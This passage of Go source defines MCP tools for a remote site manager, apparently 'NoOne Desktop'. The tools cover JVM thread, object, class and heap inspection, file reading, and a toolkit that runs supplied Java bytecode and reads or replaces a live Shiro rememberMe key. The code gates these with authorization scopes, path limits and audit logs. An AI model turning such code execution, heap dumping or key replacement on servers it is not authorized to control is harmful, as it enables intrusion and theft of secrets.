	MaxDepth           int    `json:"max_depth,omitempty" jsonschema:"Max tree depth"`
	MaxNodes           int    `json:"max_nodes,omitempty" jsonschema:"Max tree nodes"`
	MaxURLsPerLoader   int    `json:"max_urls_per_loader,omitempty" jsonschema:"Max URLs per loader"`
}

type inspectJavaHeapArgs struct {
	SiteID string `json:"site_id" jsonschema:"Target Java site ID (requires inspector:read authorization)"`
}

type histogramJavaHeapArgs struct {
	SiteID      string `json:"site_id" jsonschema:"Target Java site ID (requires inspector:manage authorization)"`
	Top         int    `json:"top,omitempty" jsonschema:"Max classes to return (default 100, max 1000)"`
	AllObjects  *bool  `json:"all_objects,omitempty" jsonschema:"Include unreachable objects (default true; false omits -all and triggers a Full GC pause)"`
	ClassFilter string `json:"class_filter,omitempty" jsonschema:"Optional class name substring filter"`
}

type dumpJavaHeapArgs struct {
	SiteID    string `json:"site_id" jsonschema:"Target Java site ID (requires inspector:manage authorization)"`
	Path      string `json:"path,omitempty" jsonschema:"Optional output .hprof path on target filesystem"`
	Live      *bool  `json:"live,omitempty" jsonschema:"Dump only live objects (default true)"`
	Overwrite *bool  `json:"overwrite,omitempty" jsonschema:"Overwrite existing output file (default true)"`
	TimeoutMS uint32 `json:"timeout_ms,omitempty" jsonschema:"Dump timeout in milliseconds (10000..600000, default 180000)"`
}

func (s *Server) ensureJavaInspectorSite(ctx context.Context, actor app.Actor, toolName, siteID, targetPath, requiredScope string) *mcp.CallToolResult {
	st, err := s.app.GetSite(ctx, siteID)
	if err != nil {
		if errors.Is(err, store.ErrNotFound) {
			s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp."+toolName, siteID, targetPath, "access_denied", &store.ActivityDetails{
				Summary:    "MCP java inspector target site not found",
				TargetPath: targetPath,
				AuthScope:  &store.ActivityAuthScope{RequiredScope: requiredScope},
				Result:     map[string]any{"error_code": "access_denied"},
			})
			return errToolResult(app.ErrAccessDenied)
		}
		return errToolResult(err)
	}
	if !strings.EqualFold(st.Runtime, "java") {
		uErr := &javainspector.Error{
			Code:    "unsupported_runtime",
			Message: fmt.Sprintf("java.inspector is only available for java sites (got %q)", st.Runtime),
		}
		s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp."+toolName, siteID, targetPath, uErr.Code, &store.ActivityDetails{
			Summary:    "MCP java inspector rejected for non-Java site",
			TargetPath: targetPath,
			Params:     map[string]any{"runtime": st.Runtime},
			AuthScope:  &store.ActivityAuthScope{RequiredScope: requiredScope},
			Result:     map[string]any{"error_code": uErr.Code, "error_message": uErr.Message},
		})
		return errToolResult(uErr)
	}
	return nil
}

func (s *Server) javaInspectorTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"inspect_java_runtime",
			"Probe a Java target JVM for Java Inspector capabilities (inline, does not occupy connector LRU cache slots). Requires inspector:read authorization.",
			"java_inspector",
			app.ScopeJavaInspectorRead,
			[]string{"java.inspector.probe", "mcp.inspect_java_runtime"},
			func(ctx context.Context, req *mcp.CallToolRequest, args inspectJavaRuntimeArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "inspect_java_runtime", args.SiteID, "runtime", app.ScopeJavaInspectorRead); denied != nil {
					return denied, nil, nil
				}
				if denied := s.ensureJavaInspectorSite(ctx, actor, "inspect_java_runtime", args.SiteID, "runtime", app.ScopeJavaInspectorRead); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.ProbeJavaInspector(ctx, actor, args.SiteID)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"inspect_java_threads",
			"Inspect Java threads (list, stack trace, or deadlock detection) via java.inspector.threads. Requires inspector:read authorization.",
			"java_inspector",
			app.ScopeJavaInspectorRead,
			[]string{"java.inspector.threads", "mcp.inspect_java_threads"},
			func(ctx context.Context, req *mcp.CallToolRequest, args inspectJavaThreadsArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "inspect_java_threads", args.SiteID, "threads", app.ScopeJavaInspectorRead); denied != nil {
					return denied, nil, nil
				}
				if denied := s.ensureJavaInspectorSite(ctx, actor, "inspect_java_threads", args.SiteID, "threads", app.ScopeJavaInspectorRead); denied != nil {
					return denied, nil, nil
				}
				action := strings.ToLower(strings.TrimSpace(args.Action))
				if action == "" {
					action = "list"
				}
				var (
					resp *app.JavaInspectorEnvelope
					err  error
				)
				switch action {
				case "list":
					resp, err = s.app.InspectJavaThreadsList(ctx, actor, args.SiteID, javainspector.ThreadsListRequest{
						NameContains:  args.NameContains,
						State:         args.State,
						Daemon:        args.Daemon,
						GroupContains: args.GroupContains,
						Sort:          args.Sort,
						Page:          args.Page,
						PageSize:      args.PageSize,
					})
				case "stack":
					resp, err = s.app.InspectJavaThreadStack(ctx, actor, args.SiteID, javainspector.ThreadsStackRequest{
						ThreadID:     args.ThreadID,
						ThreadName:   args.ThreadName,
						MaxFrames:    args.MaxFrames,
						IncludeLocks: args.IncludeLocks,
					})
				case "deadlock":
					resp, err = s.app.InspectJavaThreadDeadlocks(ctx, actor, args.SiteID, javainspector.ThreadsDeadlockRequest{
						IncludeStacks: args.IncludeStacks,
						MaxFrames:     args.MaxFrames,
					})
				default:
					s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.inspect_java_threads", args.SiteID, action, "invalid_action", &store.ActivityDetails{
						Summary:    "MCP inspect_java_threads rejected invalid action",
						TargetPath: action,
						AuthScope:  &store.ActivityAuthScope{RequiredScope: app.ScopeJavaInspectorRead},
						Result:     map[string]any{"error_code": "invalid_action"},
					})
					return errToolResult(&javainspector.Error{Code: "invalid_action", Message: "action must be list, stack, or deadlock"}), nil, nil
				}
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"interrupt_java_thread",
			"Send Thread.interrupt() to a non-protected target JVM thread (current/container/system threads are blocked). Requires inspector:manage authorization.",
			"java_inspector",
			app.ScopeJavaInspectorManage,
			[]string{"java.inspector.thread_interrupt", "mcp.interrupt_java_thread"},
			func(ctx context.Context, req *mcp.CallToolRequest, args interruptJavaThreadArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "interrupt_java_thread", args.SiteID, fmt.Sprintf("thread:%d", args.ThreadID), app.ScopeJavaInspectorManage); denied != nil {
					return denied, nil, nil
				}
				if denied := s.ensureJavaInspectorSite(ctx, actor, "interrupt_java_thread", args.SiteID, fmt.Sprintf("thread:%d", args.ThreadID), app.ScopeJavaInspectorManage); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.InterruptJavaThread(ctx, actor, args.SiteID, javainspector.ThreadInterruptRequest{
					ThreadID: args.ThreadID,
					Reason:   args.Reason,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"search_java_objects",
			"Discover object roots, search the JVM object graph safely (without invoking app getters/toString/equals/hashCode), or inspect an object by structured path via java.inspector.objects. Requires inspector:read authorization.",
			"java_inspector",
			app.ScopeJavaInspectorRead,
			[]string{"java.inspector.objects", "mcp.search_java_objects"},
			func(ctx context.Context, req *mcp.CallToolRequest, args searchJavaObjectsArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "search_java_objects", args.SiteID, args.RootKind, app.ScopeJavaInspectorRead); denied != nil {
					return denied, nil, nil
				}
				if denied := s.ensureJavaInspectorSite(ctx, actor, "search_java_objects", args.SiteID, args.RootKind, app.ScopeJavaInspectorRead); denied != nil {
					return denied, nil, nil
				}
				action := strings.ToLower(strings.TrimSpace(args.Action))
				if action == "" {
					action = "roots"
				}
				var (
					resp *app.JavaInspectorEnvelope
					err  error
				)
				switch action {
				case "roots":
					resp, err = s.app.InspectJavaObjectRoots(ctx, actor, args.SiteID)
				case "search":
					resp, err = s.app.SearchJavaObjects(ctx, actor, args.SiteID, javainspector.ObjectsSearchRequest{
						RootKind:           args.RootKind,
						ContextPath:        args.ContextPath,
						ThreadID:           args.ThreadID,
						ThreadName:         args.ThreadName,
						LoaderID:           args.LoaderID,
						ClassFilter:        args.ClassFilter,
						Match:              args.Match,
						IncludeSubtypes:    args.IncludeSubtypes,
						FieldFilter:        args.FieldFilter,
						ValueFilter:        args.ValueFilter,
						ValueMatch:         args.ValueMatch,
						IncludeMetaObjects: args.IncludeMetaObjects,
						MaxDepth:           args.MaxDepth,
						MaxNodes:           args.MaxNodes,
						MaxResults:         args.MaxResults,
						MaxArrayLength:     args.MaxArrayLength,
						MaxStringLength:    args.MaxStringLength,
						TimeoutMS:          args.TimeoutMS,
					})
				case "inspect":
					resp, err = s.app.InspectJavaObject(ctx, actor, args.SiteID, javainspector.ObjectsInspectRequest{
						RootKind:        args.RootKind,
						ContextPath:     args.ContextPath,
						ThreadID:        args.ThreadID,
						ThreadName:      args.ThreadName,
						LoaderID:        args.LoaderID,
						Path:            args.Path,
						MaxFields:       args.MaxFields,
						MaxArrayLength:  args.MaxArrayLength,
						MaxStringLength: args.MaxStringLength,
					})
				default:
					s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.search_java_objects", args.SiteID, action, "invalid_action", &store.ActivityDetails{
						Summary:    "MCP search_java_objects rejected invalid action",
						TargetPath: action,
						AuthScope:  &store.ActivityAuthScope{RequiredScope: app.ScopeJavaInspectorRead},
						Result:     map[string]any{"error_code": "invalid_action"},
					})
					return errToolResult(&javainspector.Error{Code: "invalid_action", Message: "action must be roots, search, or inspect"}), nil, nil
				}
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"search_java_classes",
			"Search loaded/classpath classes, inspect class metadata (including safe static field previews), fetch raw class bytecode (auto/memory/disk, optionally chunked), decompile via local CFR 0.152, run memory-vs-disk tamper_check, or extract stub_metadata. Requires inspector:read authorization.",
			"java_inspector",
			app.ScopeJavaInspectorRead,
			[]string{"java.inspector.classes", "mcp.search_java_classes"},
			func(ctx context.Context, req *mcp.CallToolRequest, args searchJavaClassesArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				targetPath := strings.TrimSpace(args.ClassName)
				if targetPath == "" {
					targetPath = strings.TrimSpace(args.Pattern)
				}
				if _, denied := s.authorizePluginTool(ctx, actor, "search_java_classes", args.SiteID, targetPath, app.ScopeJavaInspectorRead); denied != nil {
					return denied, nil, nil
				}
				if denied := s.ensureJavaInspectorSite(ctx, actor, "search_java_classes", args.SiteID, targetPath, app.ScopeJavaInspectorRead); denied != nil {
					return denied, nil, nil
				}
				action := strings.ToLower(strings.TrimSpace(args.Action))
				if action == "" {
					if args.TamperCheck && strings.TrimSpace(args.ClassName) != "" && strings.TrimSpace(args.Pattern) == "" {
						action = "tamper_check"
					} else {
						action = "search"
					}
				}
				var (
					resp *app.JavaInspectorEnvelope
					err  error
				)
				switch action {
				case "search":
					resp, err = s.app.SearchJavaClasses(ctx, actor, args.SiteID, javainspector.ClassesSearchRequest{
						Pattern:  args.Pattern,
						Match:    args.Match,
						LoaderID: args.LoaderID,
						Source:   args.Source,
						Page:     args.Page,
						PageSize: args.PageSize,
					})
				case "info":
					resp, err = s.app.GetJavaClassInfo(ctx, actor, args.SiteID, javainspector.ClassesInfoRequest{
						ClassName:  args.ClassName,
						LoaderID:   args.LoaderID,
						MaxMembers: args.MaxMembers,
					})
				case "bytecode":
					resp, err = s.app.GetJavaClassBytecode(ctx, actor, args.SiteID, javainspector.ClassesBytecodeRequest{
						ClassName:      args.ClassName,
						LoaderID:       args.LoaderID,
						BytecodeSource: args.BytecodeSource,
						MaxBytes:       args.MaxBytes,
						Offset:         args.Offset,
						ChunkBytes:     args.ChunkBytes,
					})
				case "decompile":
					resp, err = s.app.DecompileJavaClass(ctx, actor, args.SiteID, javainspector.ClassesDecompileRequest{
						ClassName:      args.ClassName,
						LoaderID:       args.LoaderID,
						BytecodeSource: args.BytecodeSource,
						MaxBytes:       args.MaxBytes,
					})
				case "tamper_check":
					resp, err = s.app.CompareJavaClassBytecode(ctx, actor, args.SiteID, javainspector.ClassesTamperCheckRequest{
						ClassName: args.ClassName,
						LoaderID:  args.LoaderID,
						MaxBytes:  args.MaxBytes,
					})
				case "stub_metadata":
					resp, err = s.app.GetJavaClassStubMetadata(ctx, actor, args.SiteID, javainspector.ClassesStubMetadataRequest{
						ClassName:  args.ClassName,
						ClassNames: args.ClassNames,
						LoaderID:   args.LoaderID,
						MaxDepth:   args.MaxDepth,
						MaxClasses: args.MaxClasses,
					})
				default:
					s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.search_java_classes", args.SiteID, action, "invalid_action", &store.ActivityDetails{
						Summary:    "MCP search_java_classes rejected invalid action",
						TargetPath: action,
						AuthScope:  &store.ActivityAuthScope{RequiredScope: app.ScopeJavaInspectorRead},
						Result:     map[string]any{"error_code": "invalid_action"},
					})
					return errToolResult(&javainspector.Error{Code: "invalid_action", Message: "action must be search, info, bytecode, decompile, tamper_check, or stub_metadata"}), nil, nil
				}
				if err != nil {
					return errToolResult(err), nil, nil
				}
				out := toMap(resp)
				if args.TamperCheck && (action == "bytecode" || action == "decompile") {
					if tcResp, tcErr := s.app.CompareJavaClassBytecode(ctx, actor, args.SiteID, javainspector.ClassesTamperCheckRequest{
						ClassName: args.ClassName,
						LoaderID:  args.LoaderID,
						MaxBytes:  args.MaxBytes,
					}); tcErr == nil && tcResp != nil {
						out["tamper_check"] = tcResp.Data
					}
				}
				return nil, out, nil
			},
		),
		newToolSpec(
			"inspect_java_classloaders",
			"Inspect the target JVM ClassLoader hierarchy tree, URLs, thread TCCL refs, and container context refs via java.inspector.classloaders. Requires inspector:read authorization.",
			"java_inspector",
			app.ScopeJavaInspectorRead,
			[]string{"java.inspector.classloaders", "mcp.inspect_java_classloaders"},
			func(ctx context.Context, req *mcp.CallToolRequest, args inspectJavaClassloadersArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "inspect_java_classloaders", args.SiteID, args.FocusLoaderID, app.ScopeJavaInspectorRead); denied != nil {
					return denied, nil, nil
				}
				if denied := s.ensureJavaInspectorSite(ctx, actor, "inspect_java_classloaders", args.SiteID, args.FocusLoaderID, app.ScopeJavaInspectorRead); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.InspectJavaClassloaders(ctx, actor, args.SiteID, javainspector.ClassloadersTreeRequest{
					FocusLoaderID:      args.FocusLoaderID,
					IncludeURLs:        args.IncludeURLs,
					IncludeThreadRefs:  args.IncludeThreadRefs,
					IncludeContextRefs: args.IncludeContextRefs,
					MaxDepth:           args.MaxDepth,
					MaxNodes:           args.MaxNodes,
					MaxURLsPerLoader:   args.MaxURLsPerLoader,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"inspect_java_heap",
			"Inspect target JVM heap/memory pool/GC summary via java.memory_dump v1.1.0 info action. Requires inspector:read authorization.",
			"java_inspector",
			app.ScopeJavaInspectorRead,
			[]string{"java.inspector.heap_info", "mcp.inspect_java_heap"},
			func(ctx context.Context, req *mcp.CallToolRequest, args inspectJavaHeapArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "inspect_java_heap", args.SiteID, "heap:info", app.ScopeJavaInspectorRead); denied != nil {
					return denied, nil, nil
				}
				if denied := s.ensureJavaInspectorSite(ctx, actor, "inspect_java_heap", args.SiteID, "heap:info", app.ScopeJavaInspectorRead); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.InspectJavaHeapInfo(ctx, actor, args.SiteID)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"histogram_java_heap",
			"Run HotSpot DiagnosticCommand.gcClassHistogram via java.memory_dump v1.1.0 (all_objects defaults to true; false omits -all and triggers a Full GC pause). Requires inspector:manage authorization.",
			"java_inspector",
			app.ScopeJavaInspectorManage,
			[]string{"java.inspector.heap_histogram", "mcp.histogram_java_heap"},
			func(ctx context.Context, req *mcp.CallToolRequest, args histogramJavaHeapArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "histogram_java_heap", args.SiteID, "heap:histogram", app.ScopeJavaInspectorManage); denied != nil {
					return denied, nil, nil
				}
				if denied := s.ensureJavaInspectorSite(ctx, actor, "histogram_java_heap", args.SiteID, "heap:histogram", app.ScopeJavaInspectorManage); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.HistogramJavaHeap(ctx, actor, args.SiteID, javainspector.HeapHistogramRequest{
					Top:         args.Top,
					AllObjects:  args.AllObjects,
					ClassFilter: args.ClassFilter,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"dump_java_heap",
			"Dump target JVM heap to an .hprof file via java.memory_dump v1.1.0 (enforces allowed_roots when configured; live and overwrite default to true). Requires inspector:manage authorization.",
			"java_inspector",
			app.ScopeJavaInspectorManage,
			[]string{"java.inspector.heap_dump", "mcp.dump_java_heap"},
			func(ctx context.Context, req *mcp.CallToolRequest, args dumpJavaHeapArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				path := strings.TrimSpace(args.Path)
				allowedRoots, denied := s.authorizePluginTool(ctx, actor, "dump_java_heap", args.SiteID, path, app.ScopeJavaInspectorManage)
				if denied != nil {
					return denied, nil, nil
				}
				if denied := s.ensureJavaInspectorSite(ctx, actor, "dump_java_heap", args.SiteID, path, app.ScopeJavaInspectorManage); denied != nil {
					return denied, nil, nil
				}
				if len(allowedRoots) > 0 && path != "" {
					if err := fsmanager.CheckAllowedRoots(path, allowedRoots); err != nil {
						s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.dump_java_heap", args.SiteID, path, "permission_denied", &store.ActivityDetails{
							Summary:    "MCP heap dump path denied outside allowed_roots",
							TargetPath: path,
							Params:     map[string]any{"path": path},
							AuthScope:  &store.ActivityAuthScope{RequiredScope: app.ScopeJavaInspectorManage, AllowedRoots: allowedRoots},
							Result:     map[string]any{"error_code": "permission_denied", "error_message": err.Error()},
							HighRisk:   true,
						})
						return errToolResult(&javainspector.Error{Code: "permission_denied", Message: err.Error()}), nil, nil
					}
				}
				resp, err := s.app.DumpJavaHeap(ctx, actor, args.SiteID, javainspector.HeapDumpRequest{
					Path:         path,
					Live:         args.Live,
					Overwrite:    args.Overwrite,
					TimeoutMS:    args.TimeoutMS,
					AllowedRoots: allowedRoots,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
	}
}

type runTargetToolkitArgs struct {
	SiteID    string            `json:"site_id" jsonschema:"Target Java site ID (requires per-site plugin:manage authorization)"`
	PluginID  string            `json:"plugin_id" jsonschema:"Toolkit plugin: archive.pack, java.memory_dump, java.bytecode, or java.shiro_key"`
	Args      map[string]string `json:"args,omitempty" jsonschema:"Plugin-specific string arguments; see the plugin documentation and default argument templates in the Plugins view"`
	TimeoutMS uint32            `json:"timeout_ms,omitempty" jsonschema:"Optional timeout in milliseconds (defaults per plugin, up to the normal session maximum)"`
}

var targetToolkitPluginIDs = map[string]bool{
	assets.PluginIDArchivePack:    true,
	assets.PluginIDMemoryDump:     true,
	assets.PluginIDBytecodeLoader: true,
	assets.PluginIDShiroKey:       true,
}

func enforceBuiltinPluginAllowedRoots(pluginID string, rawArgs map[string]string, roots []string) (map[string]string, string, error) {
	if len(roots) == 0 {
		return rawArgs, "", nil
	}
	pid := strings.ToLower(strings.TrimSpace(pluginID))
	if pid != assets.PluginIDArchivePack && pid != assets.PluginIDMemoryDump &&
		pid != assets.PluginIDBytecodeLoader && pid != assets.PluginIDHTTPDownload &&
		pid != assets.PluginIDDesktopScreenshot && pid != assets.PluginIDDotNetConfigAudit &&
		pid != fsmanager.PluginID &&
		pid != assets.PluginIDDBInspector && pid != dbmanager.PluginID {
		return rawArgs, "", nil
	}
	effective := make(map[string]string, len(rawArgs)+1)
	maps.Copy(effective, rawArgs)
	effective["allowed_roots"] = strings.Join(roots, "\n")

	checkPath := func(candidate string) error {
		trimmed := strings.TrimSpace(candidate)
		if trimmed == "" {
			return nil
		}
		if err := fsmanager.CheckAllowedRoots(trimmed, roots); err != nil {
			return err
		}
		return nil
	}

	switch pid {
	case assets.PluginIDArchivePack:
		for _, key := range []string{"archive", "output", "dest", "path"} {
			if target := strings.TrimSpace(effective[key]); target != "" {
				if err := checkPath(target); err != nil {
					return nil, target, err
				}
			}
		}
		if multi := strings.TrimSpace(effective["paths"]); multi != "" {
			for line := range strings.SplitSeq(multi, "\n") {
				item := strings.TrimSpace(line)
				if item == "" {
					continue
				}
				if err := checkPath(item); err != nil {
					return nil, item, err
				}
				if strings.Contains(item, ",") {
					for part := range strings.SplitSeq(item, ",") {
						sub := strings.TrimSpace(part)
						if sub == "" {
							continue
						}
						if err := checkPath(sub); err != nil {
							return nil, sub, err
						}
					}
				}
			}
		}
	case assets.PluginIDMemoryDump:
		action := strings.ToLower(strings.TrimSpace(effective["action"]))
		if action == "" || action == "dump" {
			if target := strings.TrimSpace(effective["path"]); target != "" {
				if err := checkPath(target); err != nil {
					return nil, target, err
				}
			}
		}
	case assets.PluginIDHTTPDownload:
		action := strings.ToLower(strings.TrimSpace(effective["action"]))
		if action == "" {
			action = httpdownload.ActionStart
		}
		isWindows := slices.ContainsFunc(roots, httpdownload.IsWindowsAbsolutePath)
		target := strings.TrimSpace(effective["dest_path"])
		if target == "" {
			if action == httpdownload.ActionStart || action == httpdownload.ActionStatus || action == httpdownload.ActionCancel {
				return nil, "", httpdownload.NewError(httpdownload.CodeInvalidPath, "dest_path is required when allowed_roots is configured")
			}
		} else {
			if httpdownload.IsWindowsAbsolutePath(target) {
				isWindows = true
			}
			if err := httpdownload.ValidateDestPathForOS(target, isWindows); err != nil {
				return nil, target, err
			}
			if err := httpdownload.ValidateDestAllowedRootsForOS(target, roots, isWindows); err != nil {
				return nil, target, err
			}
		}
	case assets.PluginIDDesktopScreenshot:
		target := strings.TrimSpace(effective["output_path"])
		if err := desktopscreenshot.ValidateCaptureAllowedRoots(effective["action"], target, roots); err != nil {
			return nil, target, err
		}
	case assets.PluginIDDotNetConfigAudit:
		if target := strings.TrimSpace(effective["config_path"]); target != "" {
			if err := checkPath(target); err != nil {
				return nil, target, err
			}
		}
	case fsmanager.PluginID:
		for _, key := range []string{"path", "new_path", "dest_path"} {
			if target := strings.TrimSpace(effective[key]); target != "" {
				if err := checkPath(target); err != nil {
					return nil, target, err
				}
			}
		}
	case assets.PluginIDDBInspector:
		for _, key := range []string{"scan_roots", "roots", "paths", "path"} {
			if multi := strings.TrimSpace(effective[key]); multi != "" {
				for line := range strings.SplitSeq(multi, "\n") {
					item := strings.TrimSpace(line)
					if item == "" {
						continue
					}
					if err := checkPath(item); err != nil {
						return nil, item, err
					}
				}
			}
		}
	case dbmanager.PluginID:
		for _, key := range []string{"file", "path", "db_path"} {
			if target := strings.TrimSpace(effective[key]); target != "" {
				if err := checkPath(target); err != nil {
					return nil, target, err
				}
			}
		}
		for _, key := range []string{"libs", "provider_paths"} {
			if multi := strings.TrimSpace(effective[key]); multi != "" {
				parts := strings.FieldsFunc(multi, func(r rune) bool {
					return r == '\n' || r == '\r' || r == ';' || r == ','
				})
				for _, part := range parts {
					item := strings.TrimSpace(part)
					if item == "" {
						continue
					}
					if err := checkPath(item); err != nil {
						return nil, item, err
					}
				}
			}
		}
	}
	return effective, "", nil
}

func (s *Server) denyBuiltinPluginPath(ctx context.Context, actor app.Actor, toolName, siteID, requiredScope, pluginID, deniedPath string, err error) *mcp.CallToolResult {
	scopes, effectiveRoots, expiresAt, expired := s.app.EffectiveSitePluginPermission(ctx, siteID)
	authScope := &store.ActivityAuthScope{
		RequiredScope: requiredScope,
		Scopes:        scopes,
		AllowedRoots:  effectiveRoots,
		Expired:       expired,
	}
	if expiresAt != nil {
		authScope.ExpiresAt = *expiresAt
	}
	reasonCode := desktopscreenshot.ReasonCodeOf(err)
	params := map[string]any{
		"tool":      toolName,
		"plugin_id": pluginID,
		"path":      deniedPath,
	}
	result := map[string]any{
		"error_code":    "permission_denied",
		"error_message": err.Error(),
	}
	if reasonCode != "" {
		params["reason_code"] = reasonCode
		result["reason_code"] = reasonCode
	}
	s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp."+toolName, siteID, deniedPath, "permission_denied", &store.ActivityDetails{
		Summary:    "Plugin path outside site allowed_roots",
		Params:     params,
		TargetPath: deniedPath,
		AuthScope:  authScope,
		Result:     result,
		HighRisk:   true,
	})
	deniedMessage := err.Error()
	if de, ok := errors.AsType[*desktopscreenshot.Error](err); ok {
		deniedMessage = strings.TrimSpace(de.Message)
		if de.ReasonCode != "" {
			deniedMessage = de.ReasonCode + ": " + deniedMessage
		}
	}
	return errToolResult(&fsmanager.Error{Code: "permission_denied", Message: deniedMessage})
}

func (s *Server) authorizeJavaJNABridgeInvoke(ctx context.Context, actor app.Actor, siteID, toolAct string) *mcp.CallToolResult {
	if _, denied := s.authorizePluginTool(ctx, actor, "manage_java_jna_tool", siteID, toolAct, app.ScopeNativeExecute); denied != nil {
		return denied
	}
	return nil
}

func (s *Server) targetToolkitTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"run_target_toolkit",
			"Run an advanced Java target toolkit plugin in one authorized call: archive.pack (zip one or more target paths), java.memory_dump (heap dump to hprof), java.bytecode (load supplied class bytes and invoke a method, returning the result), or java.shiro_key (read or replace the live Shiro rememberMe cipher key). Requires per-site plugin:manage authorization.",
			"target_toolkit",
			app.ScopePluginManage,
			[]string{"archive.pack.compress", "java.memory_dump.dump", "java.bytecode.invoke", "java.shiro_key.show", "java.shiro_key.set", "mcp.run_target_toolkit"},
			func(ctx context.Context, req *mcp.CallToolRequest, args runTargetToolkitArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				pluginID := strings.TrimSpace(args.PluginID)
				roots, denied := s.authorizePluginTool(ctx, actor, "run_target_toolkit", args.SiteID, pluginID, app.ScopePluginManage)
				if denied != nil {
					return denied, nil, nil
				}
				if !targetToolkitPluginIDs[pluginID] {
					return errToolResult(fmt.Errorf("invalid_input: unsupported toolkit plugin_id %q", pluginID)), nil, nil
				}
				effectiveArgs, deniedPath, pathErr := enforceBuiltinPluginAllowedRoots(pluginID, args.Args, roots)
				if pathErr != nil {
					return s.denyBuiltinPluginPath(ctx, actor, "run_target_toolkit", args.SiteID, app.ScopePluginManage, pluginID, deniedPath, pathErr), nil, nil
				}
				resp, err := s.app.ExecBuiltinPlugin(ctx, actor, args.SiteID, pluginID, effectiveArgs, args.TimeoutMS)
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
	}
}

func (s *Server) fileReadTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"file_list",
			"List directory entries on a website (fs.manager plugin; denied by default unless file:read is authorized for this site in NoOne Desktop).",
			"file_read",
			app.ScopeFileRead,
			[]string{"file.list", "mcp.file_list"},
			func(ctx context.Context, req *mcp.CallToolRequest, args fileListArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				roots, denied := s.authorizePluginTool(ctx, actor, "file_list", args.SiteID, args.Path, app.ScopeFileRead)
				if denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.FileList(ctx, actor, args.SiteID, fsmanager.ListRequest{
					Path:         args.Path,
					Page:         args.Page,
					PageSize:     args.PageSize,
					Sort:         args.Sort,
					Order:        args.Order,
					AllowedRoots: roots,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"file_read",
			"Read a remote file with byte or line pagination (fs.manager plugin; denied by default unless file:read is authorized for this site in NoOne Desktop).",
			"file_read",
			app.ScopeFileRead,
			[]string{"file.read", "mcp.file_read"},
			func(ctx context.Context, req *mcp.CallToolRequest, args fileReadArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				roots, denied := s.authorizePluginTool(ctx, actor, "file_read", args.SiteID, args.Path, app.ScopeFileRead)
				if denied != nil {
					return denied, nil, nil
				}
